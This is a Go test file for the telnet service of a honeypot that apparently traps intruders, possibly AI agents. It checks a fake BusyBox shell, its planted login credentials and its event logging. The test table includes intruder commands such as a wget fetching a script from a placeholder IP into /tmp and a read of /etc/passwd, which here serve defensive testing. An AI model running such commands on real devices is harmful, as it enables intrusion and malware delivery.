package telnet

import (
	"bufio"
	"bytes"
	"context"
	"io"
	"net"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lupseIV/deception-realism-llm-agents/chamber/internal/assemble"
	"github.com/lupseIV/deception-realism-llm-agents/chamber/internal/facts"
	"github.com/lupseIV/deception-realism-llm-agents/chamber/internal/master"
	"github.com/lupseIV/deception-realism-llm-agents/chamber/internal/traplog"
)

type testRuntime struct{ addr map[int]string }

func (*testRuntime) WriteFile(context.Context, string, []byte, time.Time) error  { return nil }
func (*testRuntime) AppendFile(context.Context, string, []byte, time.Time) error { return nil }
func (r *testRuntime) ListenTCP(_ context.Context, _ string, port int) (net.Listener, error) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err == nil {
		r.addr[port] = ln.Addr().String()
	}
	return ln, err
}

type events struct {
	mu sync.Mutex
	ev []traplog.Event
}

func (e *events) emit(ev traplog.Event) { e.mu.Lock(); e.ev = append(e.ev, ev); e.mu.Unlock() }

func (e *events) of(k traplog.Kind) []traplog.Event {
	e.mu.Lock()
	defer e.mu.Unlock()
	var out []traplog.Event
	for _, ev := range e.ev {
		if ev.Kind == k {
			out = append(out, ev)
		}
	}
	return out
}

// in plants telnet-credentials "cam" as telnetcreds does at high realism.
func in(mode string) facts.Facts {
	f := facts.Facts{
		master.RealismKey:                            mode,
		facts.RunSeed:                                "7",
		facts.TokenKey("cam", facts.TokenType):       "telnet-credentials",
		facts.TokenKey("cam", facts.TokenTelnetUser): "root",
		facts.TokenKey("rtr", facts.TokenType):       "telnet-credentials",
		facts.TokenKey("rtr", facts.TokenTelnetUser): "admin",
		facts.TokenKey("creds", facts.TokenType):     "aws-credentials",
	}
	f.Secret(facts.TokenKey("cam", facts.TokenTelnetPassword), "xc3511-planted")
	f.Secret(facts.TokenKey("rtr", facts.TokenTelnetPassword), "rtr-pw")
	return f
}

func start(t *testing.T, mode, bind string) (*testRuntime, *events) {
	t.Helper()
	l, _ := New(assemble.LayerSpec{Kind: Kind, ID: "device", Bind: bind})
	if _, err := l.Build(context.Background(), in(mode)); err != nil {
		t.Fatal(err)
	}
	rt, ev := &testRuntime{addr: map[int]string{}}, &events{}
	s := l.(master.Service)
	if err := s.Start(context.Background(), rt, ev.emit); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if err := s.Stop(context.Background()); err != nil {
			t.Error(err)
		}
	})
	return rt, ev
}

type client struct {
	t *testing.T
	c net.Conn
	r *bufio.Reader
}

func dial(t *testing.T, addr string) *client {
	t.Helper()
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	_ = c.SetDeadline(time.Now().Add(2 * time.Second))
	return &client{t, c, bufio.NewReader(c)}
}

// until reads up to and including s.
func (c *client) until(s string) string {
	c.t.Helper()
	var b bytes.Buffer
	for !strings.HasSuffix(b.String(), s) {
		x, err := c.r.ReadByte()
		if err != nil {
			c.t.Fatalf("waiting for %q, got %q: %v", s, b.String(), err)
		}
		b.WriteByte(x)
	}
	return b.String()
}

// send types a line the way a telnet client does, ending in \r\0.
func (c *client) send(line string) {
	_, _ = c.c.Write([]byte(line + "\r\x00"))
}

func (c *client) login(user, pw string) string {
	c.t.Helper()
	c.until("login: ")
	c.send(user)
	c.until("Password: ")
	c.send(pw)
	return c.until("\r\n")
}

// run sends a command and returns what is printed before the next prompt.
func (c *client) run(cmd, prompt string) string {
	c.t.Helper()
	c.send(cmd)
	out := c.until(prompt)
	return strings.TrimSuffix(strings.TrimPrefix(out, cmd+"\r\n"), prompt)
}

func TestFaithfulShell(t *testing.T) {
	rt, ev := start(t, "faithful", "cam")
	c := dial(t, rt.addr[2323])
	if g := c.until("login: "); !strings.HasPrefix(g, string(greeting)) {
		t.Errorf("greeting = %q", g)
	}
	// a client's own negotiation is ignored, IAC DO ECHO then a subnegotiation
	_, _ = c.c.Write([]byte{iac, 253, echo, iac, sb, 31, 0, 80, 0, 24, iac, se})
	c.send("root")
	c.until("Password: ")
	c.send("xc3511-planted")
	if b := c.until("# "); !strings.Contains(b, "BusyBox v1.19.4") {
		t.Errorf("banner = %q", b)
	}
	for cmd, want := range map[string]string{
		"id":                                "uid=0(root) gid=0(root)\r\n",
		"uname -a":                          kernel + "\r\n",
		"/bin/busybox ECCHI":                "ECCHI: applet not found\r\n",
		"busybox cat /etc/passwd":           "root:x:0:0:root:/root:/bin/sh\r\n",
		"enable; system; shell; sh; whoami": "root\r\n",
		"wget http://198.51.100.7/x.sh -O /tmp/x": "wget: bad address '198.51.100.7'\r\n",
		"nmap": "-sh: nmap: not found\r\n",
	} {
		if got := c.run(cmd, "# "); got != want {
			t.Errorf("%s = %q, want %q", cmd, got, want)
		}
	}
	c.run("cd /proc", "# ")
	if got := c.run("ls", "# "); got != "cpuinfo  mounts  version\r\n" {
		t.Errorf("ls /proc = %q", got)
	}
	c.send("exit")
	if _, err := io.ReadAll(c.r); err != nil {
		t.Errorf("exit did not close: %v", err)
	}

	if u := ev.of(traplog.Use); len(u) != 1 || u[0].TokenID != "cam" || u[0].Username != "root" || u[0].Protocol != "telnet" {
		t.Errorf("use = %+v", u)
	}
	cmds := ev.of(traplog.Command)
	if len(cmds) != 10 || cmds[len(cmds)-1].Command != "exit" || cmds[0].Username != "root" {
		t.Errorf("commands = %+v", cmds)
	}
	for _, e := range ev.e() {
		if strings.Contains(e.Command+e.Auth+e.Username, "xc3511-planted") {
			t.Errorf("password logged: %+v", e)
		}
	}
}

func (e *events) e() []traplog.Event {
	e.mu.Lock()
	defer e.mu.Unlock()
	return append([]traplog.Event(nil), e.ev...)
}

func TestFaithfulDeniesOtherLoginsAndHangsUp(t *testing.T) {
	rt, ev := start(t, "faithful", "cam")
	c := dial(t, rt.addr[23])
	for _, l := range [][2]string{{"root", "wrong"}, {"admin", "rtr-pw"}, {"admin", "xc3511-planted"}} {
		c.login(l[0], l[1])
		c.until("Login incorrect\r\n")
	}
	if rest, err := io.ReadAll(c.r); err != nil || len(rest) != 0 {
		t.Errorf("after 3 tries: %q, %v", rest, err)
	}
	if a, u := ev.of(traplog.Auth), ev.of(traplog.Use); len(a) != 1 || len(u) != 2 || u[0].TokenID != "rtr" {
		t.Errorf("auth = %+v, use = %+v", a, u)
	}
}

func TestFaithfulUnboundAcceptsAnyPlanted(t *testing.T) {
	rt, _ := start(t, "faithful", "")
	c := dial(t, rt.addr[23])
	c.login("admin", "rtr-pw")
	c.until("# ")
}

func TestGenericDeniesPlantedLogin(t *testing.T) {
	rt, ev := start(t, "generic", "cam")
	c := dial(t, rt.addr[23])
	c.login("root", "xc3511-planted")
	c.until("Login incorrect\r\n")
	if u := ev.of(traplog.Use); len(u) != 1 || u[0].TokenID != "cam" || u[0].Mode != "generic" {
		t.Errorf("use = %+v", u)
	}
}

func TestRefused(t *testing.T) {
	rt, ev := start(t, "refused", "cam")
	for _, port := range Ports {
		c := dial(t, rt.addr[port])
		if n, err := c.c.Read(make([]byte, 64)); n != 0 || err == nil {
			t.Errorf("port %d answered %d bytes, %v", port, n, err)
		}
	}
	for end := time.Now().Add(time.Second); len(ev.of(traplog.Connect)) < 2 && time.Now().Before(end); {
		time.Sleep(5 * time.Millisecond)
	}
	if len(ev.of(traplog.Connect)) != 2 {
		t.Errorf("events = %+v", ev.e())
	}
}

func TestBuildRejects(t *testing.T) {
	for name, c := range map[string]struct {
		bind string
		in   facts.Facts
		want string
	}{
		"aws bind":         {"creds", in("faithful"), "not telnet-credentials"},
		"bad mode":         {"cam", in("max"), "unknown network realism"},
		"nothing to login": {"", facts.Facts{master.RealismKey: "faithful"}, "no telnet-credentials"},
	} {
		l, _ := New(assemble.LayerSpec{Kind: Kind, ID: "device", Bind: c.bind})
		if _, err := l.Build(context.Background(), c.in); err == nil || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: %v", name, err)
		}
	}
}
